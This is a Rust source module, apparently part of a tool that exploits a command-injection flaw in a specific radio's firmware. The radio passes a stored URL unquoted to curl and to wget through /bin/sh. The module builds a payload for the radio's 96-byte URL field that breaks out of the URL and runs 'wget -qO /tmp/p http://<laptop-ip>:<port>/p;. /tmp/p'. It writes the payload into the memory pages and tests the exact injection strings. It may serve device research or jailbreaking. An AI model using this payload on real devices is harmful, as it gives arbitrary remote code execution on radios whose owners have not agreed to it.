//! The reflector hosts URL payload and its bytes in the radio memory.
//!
//! The radio's panel program `ex5240-Head_main` passes the URL to `curl`
//! unquoted, and the `ircddbgatewayd` XLX host downloader builds
//! `wget -q -O <temp> <URL>` and runs it through `/bin/sh -c` with the URL
//! unquoted. The URL field is the 96-byte printable ASCII field at `0x51901`
//! in the primary page `0x51900`. The payload shell-quotes the probe URL, then
//! puts a `;` after it, so the shell runs the rest of the chain after the
//! first fetch:
//!
//! ```text
//! '<probe-url>';wget -qO /tmp/p http://<laptop-ip>:<port>/p;. /tmp/p
//! ```
//!
//! A single quote in the probe URL is written as `'\''`.
//!
//! The radio keeps three copies of the field at `0x51a01`, `0x51b01`, and
//! `0x51c01`, one per 256-byte copy page.

use std::net::Ipv4Addr;

use crate::error::{Error, Result};

/// The address of the 256-byte page that holds the primary URL field.
pub const PRIMARY_PAGE_ADDRESS: u32 = 0x51900;
/// The length of a URL page in bytes.
pub const PRIMARY_PAGE_LEN: usize = 256;
/// The length of a URL copy page in bytes.
pub const COPY_PAGE_LEN: usize = 256;
/// The offset of the URL field in a URL page.
pub const URL_FIELD_OFFSET: usize = 1;
/// The length of the URL field in bytes.
pub const URL_FIELD_LEN: usize = 96;
/// The addresses of the three pages that hold the URL copies.
pub const COPY_PAGE_ADDRESSES: [u32; 3] = [0x51a00, 0x51b00, 0x51c00];

/// Whether a byte is printable ASCII, from space to tilde.
const fn is_printable_ascii(byte: u8) -> bool {
    byte >= b' ' && byte <= b'~'
}

/// Build the payload for the URL field.
///
/// `probe_url` is the first URL in the chain. `None` or an empty string uses
/// `http://<laptop_ip>:<port>/x`. The probe URL must start with `http://` or
/// `https://` so it cannot be read as an option by the radio's downloader.
/// It is shell-quoted with single quotes; a single quote in it is written as
/// `'\''`. The payload is at most [`URL_FIELD_LEN`] bytes of printable ASCII.
///
/// # Errors
///
/// Returns [`Error::Url`] when the probe URL does not start with `http://` or
/// `https://`, or when the payload is longer than [`URL_FIELD_LEN`] bytes or
/// contains a byte that is not printable ASCII.
pub fn build_payload(probe_url: Option<&str>, laptop_ip: Ipv4Addr, port: u16) -> Result<String> {
    let probe = probe_url
        .filter(|url| !url.is_empty())
        .map_or_else(|| format!("http://{laptop_ip}:{port}/x"), str::to_owned);
    if !has_web_scheme(&probe) {
        return Err(Error::Url(format!(
            "probe URL must start with http:// or https://: {probe}"
        )));
    }
    let probe = crate::ssh::shell_quote_always(&probe);
    let payload = format!("{probe};wget -qO /tmp/p http://{laptop_ip}:{port}/p;. /tmp/p");
    validate_payload(&payload)?;
    Ok(payload)
}

/// Whether a URL starts with `http://` or `https://`, ignoring ASCII case.
pub(crate) fn has_web_scheme(url: &str) -> bool {
    url.get(..7)
        .is_some_and(|prefix| prefix.eq_ignore_ascii_case("http://"))
        || url
            .get(..8)
            .is_some_and(|prefix| prefix.eq_ignore_ascii_case("https://"))
}

/// Write a payload into the URL field of a 256-byte page.
///
/// Bytes `1..97` become the payload followed by NUL padding. Byte 0 and bytes
/// `97..256` keep their values.
///
/// # Errors
///
/// Returns [`Error::Url`] when the page is not [`PRIMARY_PAGE_LEN`] bytes or
/// the payload is too long or not printable ASCII.
pub fn apply_payload_to_page(page: &mut [u8], payload: &str) -> Result<()> {
    check_page_len(page)?;
    validate_payload(payload)?;
    let field = page
        .get_mut(URL_FIELD_OFFSET..URL_FIELD_OFFSET + URL_FIELD_LEN)
        .ok_or_else(|| Error::Url("URL page is too short for the URL field".to_owned()))?;
    field.fill(0);
    for (slot, byte) in field.iter_mut().zip(payload.bytes()) {
        *slot = byte;
    }
    Ok(())
}

/// Read the URL field from the 256-byte primary page.
///
/// The field is the printable ASCII text before the first NUL in bytes
/// `1..97`; every byte after the first NUL must be NUL.
///
/// # Errors
///
/// Returns [`Error::Url`] when the page is not [`PRIMARY_PAGE_LEN`] bytes, the
/// field has data after its NUL padding, or the text is not printable ASCII.
pub fn primary_field(page: &[u8]) -> Result<String> {
    field(page)
}

/// Read the URL field from one 256-byte copy page.
///
/// The copy field is at the same offset as the primary field, byte 1 of its
/// page. See [`primary_field`] for the format.
///
/// # Errors
///
/// Returns [`Error::Url`] when the page is not [`COPY_PAGE_LEN`] bytes, the
/// field has data after its NUL padding, or the text is not printable ASCII.
pub fn copy_field(page: &[u8]) -> Result<String> {
    field(page)
}

/// Return the problem with a URL field text, or `None` when it fits.
pub(crate) fn field_problem(value: &str) -> Option<String> {
    if value.len() > URL_FIELD_LEN {
        return Some(format!(
            "is {} bytes, the URL field holds at most {URL_FIELD_LEN}",
            value.len()
        ));
    }
    if !value.bytes().all(is_printable_ascii) {
        return Some("contains a byte that is not printable ASCII".to_owned());
    }
    None
}

/// Check that a payload or field text fits the URL field.
fn validate_payload(payload: &str) -> Result<()> {
    if let Some(problem) = field_problem(payload) {
        return Err(Error::Url(format!("payload {problem}")));
    }
    Ok(())
}

/// Check that a page has the expected length.
fn check_page_len(page: &[u8]) -> Result<()> {
    if page.len() != PRIMARY_PAGE_LEN {
        return Err(Error::Url(format!(
            "URL page is {} bytes, expected {PRIMARY_PAGE_LEN}",
            page.len()
        )));
    }
    Ok(())
}

/// Extract the URL field from a page.
fn field(page: &[u8]) -> Result<String> {
    check_page_len(page)?;
    let bytes = page
        .get(URL_FIELD_OFFSET..URL_FIELD_OFFSET + URL_FIELD_LEN)
        .ok_or_else(|| Error::Url("URL page is too short for the URL field".to_owned()))?;
    let length = bytes
        .iter()
        .position(|&byte| byte == 0)
        .unwrap_or(bytes.len());
    let (text, padding) = bytes.split_at(length);
    if !padding.iter().all(|&byte| byte == 0) {
        return Err(Error::Url(
            "URL field has data after its NUL padding".to_owned(),
        ));
    }
    if !text.iter().copied().all(is_printable_ascii) {
        return Err(Error::Url(
            "URL field contains a byte that is not printable ASCII".to_owned(),
        ));
    }
    std::str::from_utf8(text)
        .map(str::to_owned)
        .map_err(|_| Error::Url("URL field is not valid UTF-8".to_owned()))
}

#[cfg(test)]
mod tests {
    use super::*;

    const LAPTOP: Ipv4Addr = Ipv4Addr::new(192, 168, 88, 15);

    #[test]
    fn constants_match_the_radio_layout() {
        assert_eq!(PRIMARY_PAGE_ADDRESS, 0x51900, "primary page address");
        assert_eq!(PRIMARY_PAGE_LEN, 256, "page length");
        assert_eq!(COPY_PAGE_LEN, 256, "copy page length");
        assert_eq!(URL_FIELD_OFFSET, 1, "field offset");
        assert_eq!(URL_FIELD_LEN, 96, "field length");
        assert_eq!(
            COPY_PAGE_ADDRESSES,
            [0x51a00, 0x51b00, 0x51c00],
            "copy page addresses"
        );
    }

    #[test]
    fn default_payload_has_the_expected_form() {
        let payload = build_payload(None, LAPTOP, 8000).unwrap();
        assert_eq!(
            payload,
            "'http://192.168.88.15:8000/x';wget -qO /tmp/p http://192.168.88.15:8000/p;. /tmp/p",
            "default payload"
        );
        assert!(payload.len() <= URL_FIELD_LEN, "payload fits the field");
        assert!(
            payload.bytes().all(is_printable_ascii),
            "payload is printable ASCII"
        );
    }

    #[test]
    fn empty_probe_url_uses_the_default() {
        let default = build_payload(None, LAPTOP, 8000).unwrap();
        let empty = build_payload(Some(""), LAPTOP, 8000).unwrap();
        assert_eq!(empty, default, "empty probe URL is the default");
    }

    #[test]
    fn custom_probe_url_is_quoted() {
        let payload = build_payload(Some("https://example.test/xlx"), LAPTOP, 1234).unwrap();
        assert_eq!(
            payload,
            "'https://example.test/xlx';wget -qO /tmp/p http://192.168.88.15:1234/p;. /tmp/p",
            "custom probe URL"
        );
    }

    #[test]
    fn probe_url_metacharacters_are_quoted() {
        let payload = build_payload(Some("https://example.test/a b&c"), LAPTOP, 8000).unwrap();
        assert_eq!(
            payload,
            "'https://example.test/a b&c';wget -qO /tmp/p http://192.168.88.15:8000/p;. /tmp/p",
            "spaces and ampersands stay inside the quotes"
        );
        let payload = build_payload(Some("https://example.test/it's"), LAPTOP, 8000).unwrap();
        assert_eq!(
            payload,
            "'https://example.test/it'\\''s';wget -qO /tmp/p http://192.168.88.15:8000/p;. /tmp/p",
            "apostrophes are escaped"
        );
    }

    #[test]
    fn probe_url_must_have_a_web_scheme() {
        for url in ["-O/tmp/x", "example.test/x", "ftp://example.test/x"] {
            let error = build_payload(Some(url), LAPTOP, 8000).unwrap_err();
            assert!(
                matches!(&error, Error::Url(_)),
                "probe URL without http or https is rejected: {url}: {error}"
            );
        }
        assert!(
            build_payload(Some("HTTP://example.test/x"), LAPTOP, 8000).is_ok(),
            "scheme comparison ignores case"
        );
    }

    #[test]
    fn payload_must_fit_and_be_printable() {
        let suffix = ";wget -qO /tmp/p http://192.168.88.15:8000/p;. /tmp/p";
        let room = URL_FIELD_LEN - suffix.len() - 2;
        let prefix = "http://";
        let probe = format!("{prefix}{}", "a".repeat(room - prefix.len()));
        let payload = build_payload(Some(&probe), LAPTOP, 8000).unwrap();
        assert_eq!(payload.len(), URL_FIELD_LEN, "exactly 96 bytes fits");
        let too_long = format!("{prefix}{}", "a".repeat(room - prefix.len() + 1));
        let error = build_payload(Some(&too_long), LAPTOP, 8000).unwrap_err();
        assert!(
            matches!(&error, Error::Url(_)),
            "97 bytes is rejected: {error}"
        );
        let error = build_payload(Some("http://example.test/\u{e9}"), LAPTOP, 8000).unwrap_err();
        assert!(
            matches!(&error, Error::Url(_)),
            "non-ASCII is rejected: {error}"
        );
        assert!(
            build_payload(Some("http://example.test/a b"), LAPTOP, 8000).is_ok(),
            "space is printable ASCII and accepted"
        );
    }

    #[test]
    fn apply_writes_only_the_field() {
        let payload = build_payload(None, LAPTOP, 8000).unwrap();
        let mut page = [0xaa_u8; PRIMARY_PAGE_LEN];
        page[0] = 0x55;
        apply_payload_to_page(&mut page, &payload).unwrap();
        assert_eq!(page[0], 0x55, "byte 0 is preserved");
        assert_eq!(
            &page[1..=payload.len()],
            payload.as_bytes(),
            "payload bytes written"
        );
        assert!(
            page[1 + payload.len()..97].iter().all(|&byte| byte == 0),
            "rest of the field is NUL padded"
        );
        assert!(
            page[97..].iter().all(|&byte| byte == 0xaa),
            "bytes after the field are preserved"
        );
        assert_eq!(primary_field(&page).unwrap(), payload, "field reads back");
    }

    #[test]
    fn apply_accepts_a_full_field() {
        let payload = "x".repeat(URL_FIELD_LEN);
        let mut page = [0_u8; PRIMARY_PAGE_LEN];
        apply_payload_to_page(&mut page, &payload).unwrap();
        assert_eq!(&page[1..97], payload.as_bytes(), "full field written");
        assert_eq!(
            primary_field(&page).unwrap(),
            payload,
            "full field reads back"
        );
        let too_long = "x".repeat(URL_FIELD_LEN + 1);
        assert!(
            apply_payload_to_page(&mut page, &too_long).is_err(),
            "97 bytes is rejected"
        );
    }

    #[test]
    fn apply_rejects_wrong_page_length() {
        let mut short = [0_u8; PRIMARY_PAGE_LEN - 1];
        assert!(
            apply_payload_to_page(&mut short, "x").is_err(),
            "short page is rejected"
        );
        let mut long = [0_u8; PRIMARY_PAGE_LEN + 1];
        assert!(
            apply_payload_to_page(&mut long, "x").is_err(),
            "long page is rejected"
        );
    }

    #[test]
    fn field_rejects_bad_encoding_and_length() {
        let mut page = [0_u8; PRIMARY_PAGE_LEN];
        page[1] = b'a';
        page[2] = 0;
        page[3] = b'b';
        assert!(primary_field(&page).is_err(), "data after NUL is rejected");
        let mut page = [0_u8; PRIMARY_PAGE_LEN];
        page[1] = 0x7f;
        assert!(
            primary_field(&page).is_err(),
            "non-printable byte is rejected"
        );
        assert!(
            primary_field(&[0_u8; 10]).is_err(),
            "short page is rejected"
        );
        let empty = [0_u8; PRIMARY_PAGE_LEN];
        assert_eq!(primary_field(&empty).unwrap(), "", "empty field is valid");
    }

    #[test]
    fn copy_field_reads_a_copy_page() {
        let payload = build_payload(None, LAPTOP, 8000).unwrap();
        let mut page = [0x11_u8; PRIMARY_PAGE_LEN];
        apply_payload_to_page(&mut page, &payload).unwrap();
        assert_eq!(copy_field(&page).unwrap(), payload, "copy field reads back");
        assert!(
            copy_field(&page[..PRIMARY_PAGE_LEN - 1]).is_err(),
            "copy page must be 256 bytes"
        );
    }
}
